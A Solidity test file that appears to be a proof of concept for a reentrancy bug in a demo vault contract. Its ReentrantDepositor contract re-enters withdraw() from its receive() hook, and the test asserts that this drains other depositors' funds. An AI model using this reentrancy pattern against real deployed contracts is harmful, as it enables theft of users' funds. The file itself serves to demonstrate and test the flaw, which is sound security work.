// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {VaultDemo} from "../src/VaultDemo.sol";
import {TestBase} from "../test/TestBase.sol";

contract ReentrantDepositor {
    VaultDemo private immutable vault;

    constructor(VaultDemo target) {
        vault = target;
    }

    function deposit() external payable {
        vault.deposit{value: msg.value}();
    }

    function attack() external {
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) vault.withdraw();
    }
}

contract ReentrancyPoC is TestBase {
    function testReentrancyDrainsOtherDepositors() external {
        vm.deal(address(this), 11 ether);
        VaultDemo vault = new VaultDemo();
        vault.deposit{value: 10 ether}();

        ReentrantDepositor attacker = new ReentrantDepositor(vault);
        attacker.deposit{value: 1 ether}();
        attacker.attack();

        assertEq(address(vault).balance, 0);
        assertEq(address(attacker).balance, 11 ether);
    }
}
